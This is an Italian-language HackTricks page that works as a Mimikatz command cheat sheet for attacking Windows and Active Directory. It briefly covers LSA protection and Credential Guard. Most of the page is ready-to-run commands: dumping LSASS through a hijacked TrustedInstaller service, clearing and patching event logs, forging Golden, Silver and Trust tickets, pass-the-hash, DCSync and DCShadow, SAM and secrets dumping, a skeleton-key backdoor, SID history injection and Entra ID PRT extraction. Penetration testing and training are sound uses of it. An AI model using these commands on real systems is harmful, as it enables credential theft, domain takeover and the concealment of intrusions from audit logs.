# Mimikatz

{{#include ../../banners/hacktricks-training.md}}


**Questa pagina si basa su una pagina di [adsecurity.org](https://adsecurity.org/?page_id=1821)**. Consulta l'originale per ulteriori informazioni!<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="lm-and-clear-text-in-memory"></span>LM e testo in chiaro in memoria

A partire da Windows 8.1 e Windows Server 2012 R2, sono state implementate misure significative per proteggersi dal furto di credenziali:

- **Gli hash LM e le password in testo semplice** non vengono più archiviati in memoria, per migliorare la sicurezza. Una specifica impostazione del registro, _HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest "UseLogonCredential"_ , deve essere configurata con il valore DWORD `0` per disabilitare l'autenticazione Digest e garantire che le password "in chiaro" non vengano memorizzate nella cache di LSASS.

- **La protezione LSA** è stata introdotta per proteggere il processo Local Security Authority (LSA) dalla lettura non autorizzata della memoria e dall'iniezione di codice. A questo scopo, LSASS viene contrassegnato come processo protetto. Per attivare la protezione LSA:
  1. Modificare il registro in _HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa_ impostando `RunAsPPL` su `dword:00000001`.
  2. Implementare un oggetto Criteri di gruppo (GPO) che applichi questa modifica del registro a tutti i dispositivi gestiti.

Nonostante queste protezioni, strumenti come Mimikatz possono aggirare la protezione LSA usando driver specifici, anche se è probabile che tali azioni vengano registrate nei log eventi.

Sulle workstation moderne, la questione è ancora più rilevante perché **Credential Guard è abilitato per impostazione predefinita in molti sistemi Windows 11 22H2+ e Windows Server 2025 aggiunti a un dominio e non controller di dominio**, mentre **LSASS-as-PPL è abilitato per impostazione predefinita nelle nuove installazioni di Windows 11 22H2+**. In pratica, ciò significa che `sekurlsa::logonpasswords` spesso restituisce meno informazioni di quanto previsto dalle tecniche meno recenti e che gli operatori passano sempre più spesso a **minidump offline**, **estrazione di chiavi Kerberos (`sekurlsa::ekeys`)** o **moduli orientati a CloudAP/PRT**. Per quanto riguarda la protezione, consulta [Protezione delle credenziali di Windows](credentials-protections.md).

### <span class="translation-source-anchor" id="counteracting-sedebugprivilege-removal"></span>Contrasto alla rimozione di SeDebugPrivilege

In genere, gli amministratori dispongono di SeDebugPrivilege, che consente loro di eseguire il debug dei programmi. Questo privilegio può essere limitato per impedire dump di memoria non autorizzati, una tecnica comune usata dagli aggressori per estrarre credenziali dalla memoria. Tuttavia, anche dopo la rimozione di questo privilegio, l'account TrustedInstaller può ancora eseguire dump della memoria usando una configurazione del servizio personalizzata:

```bash
sc config TrustedInstaller binPath= "C:\\Users\\Public\\procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\lsass.dmp"
sc start TrustedInstaller
```

Ciò consente di riversare la memoria di `lsass.exe` in un file, che può quindi essere analizzato su un altro sistema per estrarre le credenziali:

```
# privilege::debug
# sekurlsa::minidump lsass.dmp
# sekurlsa::logonpasswords
```

## <span class="translation-source-anchor" id="mimikatz-options"></span>Opzioni di Mimikatz

La manomissione dei log eventi in Mimikatz consiste principalmente in due operazioni: cancellare i log eventi e applicare patch al servizio Eventi per impedire la registrazione di nuovi eventi. Di seguito sono riportati i comandi per eseguire queste operazioni:

#### <span class="translation-source-anchor" id="clearing-event-logs"></span>Cancellazione dei log eventi

Mimikatz mette a disposizione `event::clear`. Questa funzione richiama l'API di Windows per cancellare il log eventi classico selezionato. Il valore predefinito è `Security`; `/log:` seleziona un altro log e chi esegue il comando deve disporre dei diritti necessari per cancellarlo. Non è la stessa cosa di `event::drop`, che tenta di impedire la scrittura di nuovi record.<sup>[[4]](#references)</sup>

```bash
mimikatz "event::clear /log:Security" exit
```

#### <span class="translation-source-anchor" id="experimental-feature-patching-the-event-service"></span>Funzionalità sperimentale: applicazione di patch al servizio Event Logging

- **Comando**: `event::drop`
- Questo comando sperimentale è progettato per modificare il comportamento del servizio Event Logging, impedendogli di fatto di registrare nuovi eventi.
- Esempio: `mimikatz "privilege::debug" "event::drop" exit`

- Il comando `privilege::debug` assicura che Mimikatz disponga dei privilegi necessari per modificare i servizi di sistema.
- Il comando `event::drop` applica quindi una patch al servizio Event Logging.

### <span class="translation-source-anchor" id="kerberos-ticket-attacks"></span>Attacchi ai ticket Kerberos

Usa i comandi qui sotto come rapido promemoria della sintassi. Le pagine dedicate ai [Golden Ticket](../active-directory-methodology/golden-ticket.md), ai [Silver Ticket](../active-directory-methodology/silver-ticket.md), ai [Diamond Ticket](../active-directory-methodology/diamond-ticket.md) e agli [over-pass-the-hash / pass-the-key](../active-directory-methodology/over-pass-the-hash-pass-the-key.md) descrivono gli aggiornamenti più recenti relativi ad AES/PAC/opsec.

### <span class="translation-source-anchor" id="golden-ticket-creation"></span>Creazione di un Golden Ticket

Un Golden Ticket consente di impersonare utenti con accesso all'intero dominio. Comando e parametri principali:

- Comando: `kerberos::golden`
- Parameters:
  - `/domain`: il nome del dominio.
  - `/sid`: l'identificatore di sicurezza del dominio (SID).
  - `/user`: il nome utente da impersonare.
  - `/krbtgt`: l'hash NTLM dell'account del servizio KDC del dominio.
  - `/ptt`: inserisce direttamente il ticket in memoria.
  - `/ticket`: salva il ticket per un utilizzo successivo.

Example:

```bash
mimikatz "kerberos::golden /user:admin /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /krbtgt:ntlmhash /ptt" exit
```

### <span class="translation-source-anchor" id="silver-ticket-creation"></span>Creazione di un Silver Ticket

I Silver Ticket concedono l'accesso a servizi specifici. Comando e parametri principali:

- Comando: simile a quello per il Golden Ticket, ma rivolto a servizi specifici.
- Parameters:
  - `/service`: il servizio a cui rivolgersi (ad es. cifs, http).
  - Gli altri parametri sono simili a quelli del Golden Ticket.

Example:

```bash
mimikatz "kerberos::golden /user:user /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /target:service.example.com /service:cifs /rc4:ntlmhash /ptt" exit
```

### <span class="translation-source-anchor" id="trust-ticket-creation"></span>Creazione di un Trust Ticket

I ticket Trust vengono usati per accedere a risorse tra domini sfruttando le relazioni di trust. Comandi e parametri principali:

- Comando: simile al Golden Ticket, ma per le relazioni di trust.
- Parameters:
  - `/target`: il nome di dominio completo (FQDN) del dominio di destinazione.
  - `/rc4`: l'hash NTLM dell'account di trust.

Example:

```bash
mimikatz "kerberos::golden /domain:child.example.com /sid:S-1-5-21-123456789-123456789-123456789 /sids:S-1-5-21-987654321-987654321-987654321-519 /rc4:ntlmhash /user:admin /service:krbtgt /target:parent.example.com /ptt" exit
```

### <span class="translation-source-anchor" id="additional-kerberos-commands"></span>Altri comandi Kerberos

- **Elencare i ticket**:

  - Comando: `kerberos::list`
  - Elenca tutti i ticket Kerberos della sessione utente corrente.

- **Pass the Cache**: `kerberos::ptc` legge un file MIT/Heimdal `.ccache`, **non** un file `.kirbi`. Fornisci il percorso del file come argomento posizionale: `mimikatz "kerberos::ptc C:\Temp\user.ccache" exit`.<sup>[[5]](#references)</sup>

- **Pass the Ticket**: `kerberos::ptt` legge un file `.kirbi` o una directory contenente file di questo tipo. Accetta anche un percorso posizionale, non `/ticket:`: `mimikatz "kerberos::ptt C:\Temp\ticket.kirbi" exit`. Per il flusso di lavoro più ampio, consulta [Pass the Ticket](../active-directory-methodology/pass-the-ticket.md).<sup>[[6]](#references)</sup>

- **Eliminare i ticket**:
  - Comando: `kerberos::purge`
  - Rimuove tutti i ticket Kerberos dalla sessione.
  - Utile prima di usare i comandi di manipolazione dei ticket, per evitare conflitti.

### <span class="translation-source-anchor" id="over-pass-the-hash--pass-the-key"></span>Superamento dell'hash / Passaggio della chiave

Se `RC4` è disabilitato o inaffidabile, Mimikatz può inserire le **chiavi Kerberos AES128/AES256** nella sessione di accesso corrente, invece di usare soltanto un hash NT. In genere, questo è più adatto ai domini moderni che considerare `sekurlsa::pth` esclusivamente come uno strumento NTLM.<sup>[[1]](#references)</sup>

```bash
mimikatz "privilege::debug" "sekurlsa::ekeys" exit
mimikatz "sekurlsa::pth /user:svc_sql /domain:corp.local /aes256:<AES256_HEX> /run:powershell.exe" exit
mimikatz "sekurlsa::pth /user:administrator /domain:corp.local /ntlm:<NT_HASH> /impersonate" exit
```

`/impersonate` riutilizza il processo corrente invece di avviare una nuova console; è utile quando si vuole eseguire subito comandi come `lsadump::dcsync` nello stesso contesto.

### <span class="translation-source-anchor" id="active-directory-tampering"></span>Manomissione di Active Directory

- **DCShadow**: fa sì che temporaneamente una macchina operi come un controller di dominio (DC) per manipolare oggetti AD. Consulta [DCShadow](../active-directory-methodology/dcshadow.md).

  - `mimikatz "lsadump::dcshadow /object:targetObject /attribute:attributeName /value:newValue" exit`

- **DCSync**: simula un controller di dominio per richiedere dati sulle password. Consulta [DCSync](../active-directory-methodology/dcsync.md).
  - `mimikatz "lsadump::dcsync /user:targetUser /domain:targetDomain" exit`

### <span class="translation-source-anchor" id="credential-access"></span>Accesso alle credenziali

- **LSADUMP::LSA**: Estrae le credenziali da LSA.

  - `mimikatz "lsadump::lsa /inject" exit`

- **LSADUMP::NetSync**: Impersona un controller di dominio usando i dati della password di un account computer.

  - _Nessun comando specifico per NetSync fornito nel contesto originale._

- **LSADUMP::SAM**: Accede al database SAM locale.

  - `mimikatz "lsadump::sam" exit`

- **LSADUMP::Secrets**: Decritta i segreti archiviati nel registro.

  - `mimikatz "lsadump::secrets" exit`

- **LSADUMP::SetNTLM**: Imposta un nuovo hash NTLM per un utente.

  - `mimikatz "lsadump::setntlm /user:targetUser /ntlm:newNtlmHash" exit`

- **LSADUMP::Trust**: Recupera le informazioni di autenticazione delle relazioni di trust.
  - `mimikatz "lsadump::trust" exit`

### <span class="translation-source-anchor" id="cloud-credentials--entra-id"></span>Credenziali cloud / Entra ID

Negli host **Entra ID** o **aggiunti in modalità ibrida** , `sekurlsa::cloudap` può esporre il materiale del **Primary Refresh Token (PRT)** memorizzato nella cache di LSASS. Il suo `ProofOfPossesionKey.KeyValue` è il blob della chiave di sessione protetto da DPAPI, non la chiave già decrittata.<sup>[[7]](#references)[[8]](#references)</sup> Per usare `/unprotect`, esegui `dpapi::cloudapkd` come `SYSTEM` (ad esempio, `token::elevate` da una sessione Mimikatz elevata) oppure popola prima la cache delle chiavi di Mimikatz con `sekurlsa::dpapi`. Il solo `privilege::debug` non cambia il contesto del chiamante DPAPI.<sup>[[8]](#references)</sup>

```bash
mimikatz "privilege::debug" "sekurlsa::cloudap" "token::elevate" "dpapi::cloudapkd /keyvalue:<KEYVALUE> /unprotect" exit
mimikatz "dpapi::cloudapkd /context:<CONTEXT> /derivedkey:<DERIVED_KEY> /prt:<PRT>" exit
```

Copia il **corrispondente** `Context` e la `Derived Key` dal primo comando nel secondo; Mimikatz genera un nuovo contesto se non ne viene specificato uno. Anche per una chiave protetta da TPM, Mimikatz può derivare una chiave di firma usando il TPM sul dispositivo originale. Non è necessario esportare la chiave in chiaro, ma il risultato positivo della derivazione della chiave può firmare un cookie del browser.<sup>[[7]](#references)</sup>

Una stringa PRT da sola non è sufficiente, perché Microsoft Entra richiede la prova del possesso della chiave di sessione associata.<sup>[[9]](#references)</sup> Vedi [recupero delle chiavi DPAPI](../windows-local-privilege-escalation/dpapi-extracting-passwords.md) per altre opzioni relative alle chiavi master e [Pass the PRT](https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/pass-the-prt.html) per la catena lato cloud.

### <span class="translation-source-anchor" id="miscellaneous"></span>Varie

- **MISC::Skeleton**: Inietta una backdoor in LSASS su un controller di dominio.
  - `mimikatz "privilege::debug" "misc::skeleton" exit`

### <span class="translation-source-anchor" id="privilege-escalation"></span>Escalation dei privilegi

- **PRIVILEGE::Backup**: Acquisisce i diritti di backup.

  - `mimikatz "privilege::backup" exit`

- **PRIVILEGE::Debug**: Ottiene i privilegi di debug.
  - `mimikatz "privilege::debug" exit`

### <span class="translation-source-anchor" id="credential-dumping"></span>Estrazione delle credenziali

- **SEKURLSA::LogonPasswords**: Mostra le credenziali degli utenti che hanno effettuato l'accesso.

  - `mimikatz "sekurlsa::logonpasswords" exit`

- **SEKURLSA::Tickets**: Estrae i ticket Kerberos dalla memoria.
  - `mimikatz "sekurlsa::tickets /export" exit`

### <span class="translation-source-anchor" id="sid-and-token-manipulation"></span>Manipolazione di SID e token

- **SID::add/modify**: modifica SID e SIDHistory.

  - Aggiungi: `mimikatz "sid::add /user:targetUser /sid:newSid" exit`
  - Modifica: _Nessun comando specifico per la modifica nel contesto originale._

- **TOKEN::Elevate**: impersona i token.
  - `mimikatz "token::elevate /domainadmin" exit`

### <span class="translation-source-anchor" id="terminal-services"></span>Servizi terminal

- **TS::MultiRDP**: consente più sessioni RDP.

  - `mimikatz "ts::multirdp" exit`

- **TS::Sessions**: elenca le sessioni TS/RDP.
  - _Nel contesto originale non è stato fornito alcun comando specifico per TS::Sessions._

### Vault

- Estrai le password da Windows Vault.
  - `mimikatz "vault::cred /patch" exit`




## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Gli strumenti degli hacker – moduli di Mimikatz](https://tools.thehacker.recipes/mimikatz/modules/)
- [2] [Synacktiv – WHFB e Entra ID: dai il benvenuto al tuo nuovo flusso di cache](https://www.synacktiv.com/en/publications/whfb-and-entra-id-say-hello-to-your-new-cache-flow)
- [3] [Riferimento ai comandi di Mimikatz](https://adsecurity.org/?page_id=1821)
- [4] [Codice sorgente del modulo eventi di Mimikatz](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kuhl_m_event.c)
- [5] [Codice sorgente del modulo ccache di Mimikatz](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kerberos/kuhl_m_kerberos_ccache.c)
- [6] [Codice sorgente del modulo Kerberos di Mimikatz](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kerberos/kuhl_m_kerberos.c)
- [7] [Implementazione di CloudAP DPAPI in Mimikatz](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/dpapi/packages/kuhl_m_dpapi_cloudap.c)
- [8] [Approfondimento sul Primary Refresh Token](https://dirkjanm.io/digging-further-into-the-primary-refresh-token/)
- [9] [Protezione del Primary Refresh Token di Microsoft Entra](https://learn.microsoft.com/en-us/entra/identity/devices/concept-primary-refresh-token)
{{#include ../../banners/hacktricks-training.md}}
